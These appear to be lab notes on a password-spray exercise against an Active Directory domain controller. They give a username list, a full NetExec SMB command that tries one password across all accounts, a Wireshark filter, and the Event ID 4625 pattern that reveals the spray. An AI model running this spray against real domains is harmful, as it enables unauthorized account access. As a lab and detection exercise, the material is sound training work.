# Commands I ran from Kali (password spray)

The domain controller is at `10.0.5.10`.

## 1. Build the username list

```bash
nano spray-userlist.txt
```

Six usernames, one per line (bwayne doesn't exist, so it shows a different error than a real user with a wrong password):

```
alee
jsmith
tbrown
mjones
cdiaz
bwayne
```

## 2. Run the spray with NetExec

One password (`Spring2026!`) tried against every username, so no single account gets locked:

```bash
nxc smb 10.0.5.10 -u spray-userlist.txt -p 'Spring2026!' --continue-on-success
```

- `[-]` lines are failures
- a green `[+]` line is a valid login (in my run, `tbrown`)

## 3. Watch it in Wireshark

Capture on `eth0`, then filter for the login attempts:

```
ntlmssp.auth.username
```

## What it looks like in the logs (on DC101)

Each failed attempt writes an **Event ID 4625** in the Security log. The giveaway for a spray:

- many different usernames fail
- all from one source IP (Kali's)
- all **Logon Type 3** (over the network, not someone at the keyboard)
- all within a few seconds
